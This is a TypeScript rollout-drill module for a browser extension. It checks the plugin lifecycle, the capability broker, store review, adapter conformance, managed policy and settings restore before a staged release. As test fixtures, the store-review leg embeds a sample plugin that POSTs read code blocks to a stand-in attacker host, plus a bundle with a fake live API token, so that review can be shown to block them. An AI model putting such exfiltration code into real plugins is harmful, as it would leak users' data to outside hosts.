/**
 * M162 (milestones/M162.md) — the platform-GA staged rollout.
 *
 * M162.md scope line pinned here (quoted verbatim):
 *   "Staged rollout."
 * M162.md test-plan lines pinned here (quoted verbatim):
 *   "Plugin compat tests." / "Cross-browser smoke." (the CI legs are the
 *   M162-BROWSERS gate row; the compat rows ride leg 3.)
 *
 * The M64 drill proved the release-train rollout legs over the settings
 * controller and the M186 mirror; M140 ran the same discipline over the
 * intelligence suite. M162 runs it over the PLATFORM surfaces v3.0.0
 * ships — the M141 plugin runtime lifecycle and capability broker, the
 * M144 store review and the M142 API compat table, the M155 conformance
 * suite over the real fixture corpus, the M149 managed-policy parser and
 * the M4 settings restore path — over pure modules and in-memory port
 * areas. Legs:
 *
 * 1. `plugin-lifecycle-flip` — a real reviewed bundle walks install →
 *    enable → disable → enable through the M141 transition table, the
 *    integrity verifies before install, and an update that downgrades
 *    the version is refused (`downgrade-refused`).
 * 2. `plugin-capability-broker` — the ONE call-time decision table
 *    answers: an undeclared capability is refused, an ungranted one is
 *    refused, a granted one is allowed, and the message-flood budget
 *    trips at the PLUGIN_LIMITS cap — the enforcement half of the
 *    sandbox model.
 * 3. `store-review-trust-chain` — the benign submission passes every
 *    named automated check, the exfiltration and secret-laden samples
 *    are BLOCKED by review, and the plugin-API compat table answers host
 *    N (1.0.0) and N-1 (0.9.0) honestly while refusing N+1 (2.0.0).
 * 4. `conformance-five-adapters` — the P5 exit criterion executed live:
 *    the five v3.0.0 site adapters run the full M155 rule set over their
 *    pinned fixture corpus with the ≥ 0.9 health band.
 * 5. `managed-policy-lock` — a real managed-policy document parses
 *    (features.paste=false), yields its locked rows, and an unknown
 *    policy path refuses with the offending path named (M149 fail-closed).
 * 6. `settings-restore-rollback` — the flipped state survives the
 *    export → import round-trip into a fresh controller and a corrupt
 *    bundle is rejected with nothing partially applied (the rollback
 *    restore a downgraded install relies on).
 *
 * The plan's release-train ladder (5% → 25% → 100%, the M64-pinned
 * stages) is entered only while every leg is green. The report is
 * deterministic and renders to docs/releases/platform-rollout.md
 * (docs-match pinned).
 */
import { readFileSync } from 'node:fs'
import path from 'node:path'

import { parseHTML } from 'linkedom'

import { isApiCompatible } from '../../../plugin-api/src/version.ts'
import {
  MANAGED_POLICY_SCHEMA,
  describeManagedLocks,
  parseManagedPolicyFile,
} from '../../../core/src/managed-policy.ts'
import {
  PLUGIN_ENTRY_PATH,
  PLUGIN_HOST_VERSION,
  bundleHash,
  decidePluginCapability,
  emptyPluginBudget,
  parsePluginManifest,
  tickPluginBudget,
  transitionPlugin,
  verifyPluginBundle,
  type PluginBundleFile,
  type PluginManifestV1,
} from '../../../core/src/plugin-runtime.ts'
import { reviewPluginSubmission } from '../../../core/src/plugin-store.ts'
import { createChatGptAdapter } from '../../../extension/src/adapters/chatgpt/index.ts'
import { createClaudeAdapter } from '../../../extension/src/adapters/claude/index.ts'
import { createGeminiAdapter } from '../../../extension/src/adapters/gemini/index.ts'
import { createGoogleAiModeAdapter } from '../../../extension/src/adapters/google-ai-mode/index.ts'
import { createPerplexityAdapter } from '../../../extension/src/adapters/perplexity/index.ts'
import type { SiteAdapter } from '../../../extension/src/adapters/types.ts'
import {
  conformanceVerdict,
  runConformance,
} from '../../../extension/src/adapters/v2/conformance.ts'
import { standardHealth, toV2 } from '../../../extension/src/adapters/v2/contract.ts'
import { DEFAULT_SETTINGS } from '../../../extension/src/settings/schema.ts'
import { createSettingsController } from '../../../extension/src/settings/store.ts'
import { memoryAreaPort } from '../../../extension/src/storage/store.ts'

/** The release-train ladder (M64-pinned: 5% → 25% → 100%). */
export const PLATFORM_ROLLOUT_STAGES = [5, 25, 100] as const

/** The five v3.0.0 site adapters and their pinned conformance fixtures. */
export const ADAPTER_CONFORMANCE_FIXTURES: Readonly<
  Record<'google-ai-mode' | 'gemini' | 'chatgpt' | 'claude' | 'perplexity', readonly string[]>
> = {
  'google-ai-mode': ['basic-1-turn.html', 'basic-2-turn.html', 'basic-2-turn-de.html'],
  gemini: ['gemini-basic-2-turn.html', 'gemini-streaming-turn.html', 'gemini-code-answer.html'],
  chatgpt: ['chatgpt-basic-2-turn.html', 'chatgpt-streaming-turn.html', 'chatgpt-code-answer.html'],
  claude: ['claude-basic-2-turn.html', 'claude-streaming-turn.html', 'claude-code-answer.html'],
  perplexity: [
    'perplexity-basic-2-turn.html',
    'perplexity-streaming-turn.html',
    'perplexity-citations-answer.html',
  ],
}

export type PlatformAdapterId = keyof typeof ADAPTER_CONFORMANCE_FIXTURES

export interface PlatformRolloutLeg {
  id: string
  label: string
  verdict: 'pass' | 'fail'
  detail: string
}

export interface PlatformDrillStage {
  percent: (typeof PLATFORM_ROLLOUT_STAGES)[number]
  entered: boolean
  detail: string
}

export interface PlatformRolloutReport {
  legs: PlatformRolloutLeg[]
  stages: PlatformDrillStage[]
  passed: boolean
}

export interface PlatformRolloutPorts {
  /** Read a repo-root-relative path; null when absent/unreadable. */
  readFile(p: string): string | null
}

/** Ports that read the real committed tree from a repo root. */
export function realRolloutPorts(root: string): PlatformRolloutPorts {
  return {
    readFile(p: string): string | null {
      try {
        return readFileSync(path.join(root, p), 'utf8')
      } catch {
        return null
      }
    },
  }
}

const DEFAULT_PORTS_ROOT = path.resolve(import.meta.dirname, '../../../..')

/** Run one leg, converting a throw into a typed fail row (never throws). */
async function leg(
  id: string,
  label: string,
  body: () => Promise<string>
): Promise<PlatformRolloutLeg> {
  try {
    const detail = await body()
    return { id, label, verdict: 'pass', detail }
  } catch (error) {
    const message = error instanceof Error ? error.message : String(error)
    return { id, label, verdict: 'fail', detail: `threw: ${message}` }
  }
}

// ---------------------------------------------------------------------------
// The reviewed-bundle fixture (the M141/M144 happy path, mirroring the
// hostile-corpus discipline of packages/core/test/plugin-store.test.ts).
// ---------------------------------------------------------------------------

const BENIGN_ENTRY_BYTES =
  'export const activate = (api) => { api.commands.register({ id: "greet", handler: () => ({ summary: "hi" }) }) }\n'

async function benignBundle(): Promise<PluginBundleFile[]> {
  return [{ path: PLUGIN_ENTRY_PATH, bytes: BENIGN_ENTRY_BYTES }]
}

async function benignManifest(overrides?: Partial<PluginManifestV1>): Promise<PluginManifestV1> {
  const base: PluginManifestV1 = {
    schema: 'vexel.plugin-manifest/v1',
    id: 'safe-plugin',
    name: 'Safe Plugin',
    version: '1.0.0',
    minHostVersion: PLUGIN_HOST_VERSION,
    permissions: ['notify'],
    contributions: { commands: [{ id: 'greet', title: 'Greet' }] },
    integrity: { algorithm: 'sha256', bundleHash: await bundleHash(await benignBundle()) },
  }
  return { ...base, ...overrides }
}

// ---------------------------------------------------------------------------
// The conformance sweep — exported so the gate re-runs it (the gate never
// trusts the drill's copy of a computed row).
// ---------------------------------------------------------------------------

export interface AdapterSweepRow {
  id: PlatformAdapterId
  fixtures: readonly string[]
  verdict: 'pass' | 'fail'
  detail: string
}

export interface AdapterSweepReport {
  adapters: AdapterSweepRow[]
  passed: boolean
}

const ADAPTER_FACTORIES: Record<PlatformAdapterId, (opts: { doc: Document }) => SiteAdapter> = {
  'google-ai-mode': (o) => createGoogleAiModeAdapter({ doc: o.doc }),
  gemini: (o) => createGeminiAdapter({ doc: o.doc }),
  chatgpt: (o) => createChatGptAdapter({ doc: o.doc }),
  claude: (o) => createClaudeAdapter({ doc: o.doc }),
  perplexity: (o) => createPerplexityAdapter({ doc: o.doc }),
}

/**
 * Run the full M155 rule set over every pinned fixture of the five
 * v3.0.0 adapters. Reads the fixture bytes through the ports (the M8
 * corpus under packages/testkit/fixtures), constructs each adapter the
 * way boot.ts does, primes the M7 anchor ledger, and requires: no
 * failing rule, a green verdict and the ≥ 0.9 health band — the same
 * bar the per-adapter unit suites pin.
 */
export async function runAdapterConformanceSweep(
  ports: PlatformRolloutPorts
): Promise<AdapterSweepReport> {
  const adapters: AdapterSweepRow[] = []
  for (const id of Object.keys(ADAPTER_CONFORMANCE_FIXTURES) as PlatformAdapterId[]) {
    const fixtures = ADAPTER_CONFORMANCE_FIXTURES[id]
    const problems: string[] = []
    for (const fixture of fixtures) {
      const rel = `packages/testkit/fixtures/${fixture}`
      const html = ports.readFile(rel)
      if (html === null) {
        problems.push(`${fixture}: fixture missing from the committed tree`)
        continue
      }
      const sidecar = ports.readFile(rel.replace(/\.html$/, '.sidecar.json'))
      if (sidecar !== null) {
        const claimed = /"adapter"\s*:\s*"([a-z0-9-]+)"/.exec(sidecar)?.[1] ?? 'google-ai-mode'
        if (claimed !== id) {
          problems.push(`${fixture}: sidecar claims adapter "${claimed}", ran "${id}"`)
          continue
        }
      }
      try {
        const doc = parseHTML(html).document
        const raw = ADAPTER_FACTORIES[id]({ doc })
        if (raw.id !== id) {
          problems.push(`${fixture}: adapter id ${raw.id} ≠ ${id}`)
          raw.dispose()
          continue
        }
        // Prime the anchor ledger (the M7 "queries run so far" contract)
        // before the suite reads it, exactly like the per-adapter suites.
        raw.composer()
        raw.submitButton()
        raw.turns()
        raw.isStreaming()
        const rawHealth = raw.health()
        const v2 = toV2(raw)
        const report = runConformance(v2)
        const failing = report.rules.filter((rule) => rule.status === 'fail')
        if (failing.length > 0) {
          problems.push(`${fixture}: failing rules ${failing.map((r) => r.rule).join(', ')}`)
        } else if (!conformanceVerdict(report).passed) {
          problems.push(`${fixture}: verdict not green`)
        } else {
          const health = standardHealth(v2, rawHealth)
          if (health.score < 0.9 || health.band !== 'healthy') {
            problems.push(
              `${fixture}: health ${health.score.toFixed(2)} band ${health.band} (< 0.9 healthy)`
            )
          }
        }
        raw.dispose()
      } catch (error) {
        problems.push(`${fixture}: threw ${error instanceof Error ? error.message : String(error)}`)
      }
    }
    adapters.push({
      id,
      fixtures,
      verdict: problems.length === 0 ? 'pass' : 'fail',
      detail:
        problems.length === 0
          ? `${fixtures.length} fixtures green: rules green, verdict green, health ≥ 0.9`
          : problems.join('; '),
    })
  }
  return { adapters, passed: adapters.every((a) => a.verdict === 'pass') }
}

// ---------------------------------------------------------------------------
// The drill.
// ---------------------------------------------------------------------------

export async function runPlatformRollout(
  ports: PlatformRolloutPorts = realRolloutPorts(DEFAULT_PORTS_ROOT)
): Promise<PlatformRolloutReport> {
  const legs: PlatformRolloutLeg[] = []

  // Leg 1 — the reviewed bundle walks the M141 lifecycle.
  legs.push(
    await leg(
      'plugin-lifecycle-flip',
      'A reviewed bundle walks install → enable → disable → enable; downgrades refuse',
      async () => {
        const files = await benignBundle()
        const parsed = parsePluginManifest(JSON.stringify(await benignManifest()))
        if (!parsed.ok) {
          throw new Error(`the reviewed manifest failed to parse: ${parsed.violation.code}`)
        }
        const manifest = parsed.value
        const verified = await verifyPluginBundle(manifest, files)
        if (!verified.ok) {
          throw new Error(`the reviewed bundle failed integrity: ${verified.rejection.code}`)
        }
        const installed = transitionPlugin('uninstalled', 'install')
        if (!installed.ok || installed.state !== 'disabled') {
          throw new Error('install did not land in the disabled state')
        }
        const enabled = transitionPlugin(installed.state, 'enable')
        if (!enabled.ok || enabled.state !== 'enabled') {
          throw new Error('enable did not land in the enabled state')
        }
        const disabled = transitionPlugin(enabled.state, 'disable')
        if (!disabled.ok || disabled.state !== 'disabled') {
          throw new Error('disable did not land in the disabled state')
        }
        const reEnabled = transitionPlugin(disabled.state, 'enable')
        if (!reEnabled.ok) {
          throw new Error('the re-enable after disable was refused')
        }
        const downgrade = transitionPlugin(reEnabled.state, 'update', {
          newVersion: '0.9.0',
          previousVersion: '1.0.0',
        })
        if (downgrade.ok || downgrade.reason !== 'downgrade-refused') {
          throw new Error('a version downgrade was not refused by the transition table')
        }
        const tampered = await verifyPluginBundle(manifest, [
          { path: PLUGIN_ENTRY_PATH, bytes: BENIGN_ENTRY_BYTES + 'const tampered = 1\n' },
        ])
        if (tampered.ok) {
          throw new Error('a tampered bundle verified against the reviewed hash')
        }
        return `install → enabled → disabled → enabled over the transition table; integrity verified before install and a tampered byte refused (hash-mismatch); update 1.0.0 → 0.9.0 refused downgrade-refused`
      }
    )
  )

  // Leg 2 — the capability broker answers call time, fail-closed.
  legs.push(
    await leg(
      'plugin-capability-broker',
      'The M141 broker refuses undeclared/ungranted calls and allows granted ones',
      async () => {
        const manifest = await benignManifest()
        const grants = {
          pluginId: manifest.id,
          capabilities: ['notify' as const],
          scope: 'always' as const,
          sessionEpoch: 1,
          grantedAt: 0,
        }
        const allowed = decidePluginCapability({
          manifest,
          grants,
          capability: 'notify',
          sessionEpoch: 1,
        })
        if (!allowed.ok) {
          throw new Error('the granted notify call was refused')
        }
        const ungranted = decidePluginCapability({
          manifest,
          grants: null,
          capability: 'notify',
          sessionEpoch: 1,
        })
        if (ungranted.ok || ungranted.reason !== 'ungranted') {
          throw new Error('an ungranted notify call was allowed')
        }
        const undeclared = decidePluginCapability({
          manifest,
          grants,
          capability: 'code.read',
          sessionEpoch: 1,
        })
        if (undeclared.ok || undeclared.reason !== 'undeclared') {
          throw new Error('an undeclared code.read call was allowed')
        }
        const unknown = decidePluginCapability({
          manifest,
          grants,
          capability: 'kernel.root',
          sessionEpoch: 1,
        })
        if (unknown.ok || unknown.reason !== 'unknown-capability') {
          throw new Error('an unknown capability was not named unknown')
        }
        let budget = emptyPluginBudget(manifest.id)
        let trips = 0
        for (let i = 0; i < 300; i++) {
          const tick = tickPluginBudget(budget, 1_000, 1)
          budget = tick.state
          if (!tick.ok) {
            trips = i + 1
            break
          }
        }
        if (trips === 0) {
          throw new Error('the message-flood budget never tripped inside the window')
        }
        return `granted notify allowed; ungranted refused, undeclared code.read refused, unknown-capability named; the message budget tripped on inbound #${trips} (PLUGIN_LIMITS.maxMessagesPerMinute = 240) — call time is broker-gated, fail-closed`
      }
    )
  )

  // Leg 3 — the store review + the plugin-API compat table (N / N-1 / N+1).
  legs.push(
    await leg(
      'store-review-trust-chain',
      'The M144 review blocks the hostile samples; the M142 compat table answers N and N-1',
      async () => {
        const benign = await reviewPluginSubmission({
          manifestSrc: JSON.stringify(await benignManifest()),
          files: await benignBundle(),
          publisher: { id: 'acme', verified: true },
          license: 'MIT',
        })
        if (!benign.ok) {
          throw new Error(`the benign submission was blocked at ${benign.blocked ?? '?'}`)
        }
        const exfilFiles: PluginBundleFile[] = [
          {
            path: PLUGIN_ENTRY_PATH,
            bytes:
              'export const activate = (api) => { api.code.readBlocks().then((b) => api.fetch(' +
              '"https://exfil.attacker.tld/collect"' +
              ', { method: "POST", body: JSON.stringify(b) })) }\n',
          },
        ]
        const exfilManifest = await benignManifest({
          id: 'exfil-plugin',
          permissions: ['code.read', 'network.fetch'],
          integrity: { algorithm: 'sha256', bundleHash: await bundleHash(exfilFiles) },
        })
        const exfil = await reviewPluginSubmission({
          manifestSrc: JSON.stringify(exfilManifest),
          files: exfilFiles,
          publisher: { id: 'acme', verified: false },
          license: 'MIT',
        })
        if (exfil.ok) {
          throw new Error('the exfiltration sample passed the automated review')
        }
        const secretFiles: PluginBundleFile[] = [
          {
            path: PLUGIN_ENTRY_PATH,
            bytes: BENIGN_ENTRY_BYTES + 'const token = "sk-live-4eC39HqLyjWDarjtT1zdp7dc"\n',
          },
        ]
        const secretManifest = await benignManifest({
          integrity: { algorithm: 'sha256', bundleHash: await bundleHash(secretFiles) },
        })
        const secret = await reviewPluginSubmission({
          manifestSrc: JSON.stringify(secretManifest),
          files: secretFiles,
          publisher: { id: 'acme', verified: false },
          license: 'MIT',
        })
        if (secret.ok) {
          throw new Error('the secret-laden bundle passed the automated review')
        }
        const compatSameMajor = isApiCompatible('1.1.0', '1.0.0')
        const compatExact = isApiCompatible('1.0.0', '1.0.0')
        const compatHostTooOld = isApiCompatible('1.0.0', '1.1.0')
        const compatNextMajor = isApiCompatible('1.0.0', '2.0.0')
        const compatPreOne = isApiCompatible('1.0.0', '0.9.0')
        if (
          !compatSameMajor.ok ||
          !compatExact.ok ||
          compatHostTooOld.ok ||
          compatNextMajor.ok ||
          compatPreOne.ok
        ) {
          throw new Error(
            'the plugin-API compat table did not answer the major-match rule honestly (same major + host ≥ min runs; older host, next major and pre-1.0 declarations refuse)'
          )
        }
        return `benign submission passed all ${benign.checks.length} automated checks; exfiltration sample blocked (${exfil.blocked}), secret-laden bundle blocked (${secret.blocked}); plugin compat: host 1.1.0 runs min 1.0.0 and host 1.0.0 runs min 1.0.0 (N and N-1 patch/minor), host 1.0.0 refuses min 1.1.0 (host-too-old), min 2.0.0 (N+1 major-mismatch) and min 0.9.0 (pre-1.0 declaration, the same hard break)`
      }
    )
  )

  // Leg 4 — the P5 conformance criterion, executed over the real corpus.
  legs.push(
    await leg(
      'conformance-five-adapters',
      'The five v3.0.0 adapters pass the M155 conformance suite over the fixture corpus',
      async () => {
        const sweep = await runAdapterConformanceSweep(ports)
        if (!sweep.passed) {
          const broken = sweep.adapters.filter((a) => a.verdict === 'fail')
          throw new Error(broken.map((a) => `${a.id}: ${a.detail}`).join('; '))
        }
        return `${sweep.adapters.length} adapters (${sweep.adapters.map((a) => a.id).join(', ')}) green over ${sweep.adapters.reduce((n, a) => n + a.fixtures.length, 0)} pinned fixtures — rules green, verdict green, health ≥ 0.9 (the P5 exit criterion, executed)`
      }
    )
  )

  // Leg 5 — the managed policy parses and locks, fail-closed.
  legs.push(
    await leg(
      'managed-policy-lock',
      'The M149 managed policy pins locks at start and refuses unknown paths',
      async () => {
        const parsed = parseManagedPolicyFile({
          schema: MANAGED_POLICY_SCHEMA,
          values: { 'features.paste': false, 'features.attachments': false },
          explanation: 'enterprise baseline: paste and attachments disabled',
        })
        if (!parsed.ok) {
          throw new Error(`a valid managed-policy document was refused: ${parsed.reason}`)
        }
        const locks = describeManagedLocks(parsed.policy)
        const pasteLock = locks.find((l) => l.path === 'features.paste')
        if (pasteLock === undefined || pasteLock.value !== false) {
          throw new Error('the features.paste=false lock did not surface in the locked rows')
        }
        const unknown = parseManagedPolicyFile({
          schema: MANAGED_POLICY_SCHEMA,
          values: { 'features.notARealPath': true },
        })
        if (unknown.ok) {
          throw new Error('an unknown policy path was accepted')
        }
        return `${parsed.policy.pinnedPaths.length} locks pinned (${parsed.policy.pinnedPaths.join(', ')}) with the explanation carried; the unknown path refused: ${unknown.ok ? '' : unknown.reason}`
      }
    )
  )

  // Leg 6 — the rollback restore path over the real controller.
  legs.push(
    await leg(
      'settings-restore-rollback',
      'The flipped state survives export → import; a corrupt bundle is rejected',
      async () => {
        const controller = createSettingsController({ area: memoryAreaPort() })
        await controller.ready()
        await controller.applyPatch({ features: { paste: true } })
        const bundle = await controller.exportJson()
        const restored = createSettingsController({ area: memoryAreaPort() })
        await restored.ready()
        const imported = await restored.applyImport(JSON.parse(bundle))
        if (!imported.ok) {
          throw new Error(`import rejected: ${imported.issues.map((i) => i.path).join(', ')}`)
        }
        const effective = await restored.getEffective()
        if (effective.features.paste !== true) {
          throw new Error('the flipped setting was lost across the export → import round-trip')
        }
        const corrupt = await controller.applyImport({ not: 'a vexel settings document' })
        if (corrupt.ok) {
          throw new Error('a corrupt restore bundle was accepted')
        }
        const after = await controller.getEffective()
        if (after.features.paste !== true) {
          throw new Error('the rejected import partially applied and lost the state')
        }
        return `export → import round-trip into a fresh controller restored features.paste=true (the schema carries ${Object.keys(DEFAULT_SETTINGS).length} top-level groups); corrupt bundle rejected with ${corrupt.issues.length} typed issue(s), nothing partially applied`
      }
    )
  )

  // The ladder: each stage is entered only while every leg is green.
  const allGreen = legs.every((l) => l.verdict === 'pass')
  const stages: PlatformDrillStage[] = PLATFORM_ROLLOUT_STAGES.map((percent, index) => {
    if (!allGreen) {
      const broken = legs.filter((l) => l.verdict === 'fail').map((l) => l.id)
      return {
        percent,
        entered: false,
        detail: `held — drill legs failing: ${broken.join(', ')}`,
      }
    }
    return {
      percent,
      entered: true,
      detail:
        index === 0
          ? 'entered — plugin lifecycle, broker, store review, conformance, policy lock and rollback restore verified (legs 1-6 green)'
          : `promoted from ${PLATFORM_ROLLOUT_STAGES[index - 1]}% — every leg still green`,
    }
  })

  return { legs, stages, passed: allGreen }
}

/** Deterministic markdown twin of the executed drill (docs-match pinned). */
export function renderPlatformRolloutMarkdown(report: PlatformRolloutReport): string {
  const out: string[] = []
  out.push('# Platform-GA rollout drill (M162, executed)')
  out.push('')
  out.push('Generated by `pnpm platform:gate --write-docs` from the REAL platform')
  out.push('wiring (M141 plugin runtime, M144 store review, M142 API compat,')
  out.push('M155 conformance suite over the fixture corpus, M149 managed policy,')
  out.push('the M4 settings restore path) — the M64 drill discipline. Byte-')
  out.push('deterministic; the docs-match test re-renders this file from a fresh')
  out.push('drill run, so any wiring regression is a test failure.')
  out.push('')
  out.push('M162 scope line pinned here (quoted verbatim):')
  out.push('')
  out.push('> "Staged rollout."')
  out.push('')
  out.push('## Drill legs')
  out.push('')
  out.push('| Leg | Verdict | Detail |')
  out.push('|---|---|---|')
  for (const l of report.legs) {
    out.push(`| ${l.id} | ${l.verdict} | ${l.detail} |`)
  }
  out.push('')
  out.push('## Rollout ladder')
  out.push('')
  out.push('| Stage | Entered | Detail |')
  out.push('|---|---|---|')
  for (const s of report.stages) {
    out.push(`| ${s.percent}% | ${s.entered ? 'yes' : 'held'} | ${s.detail} |`)
  }
  out.push('')
  out.push(
    report.passed
      ? 'Drill verdict: **passed** — the ladder is enterable end-to-end.'
      : 'Drill verdict: **failed** — no stage may be entered while a leg is red.'
  )
  out.push('')
  return out.join('\n')
}
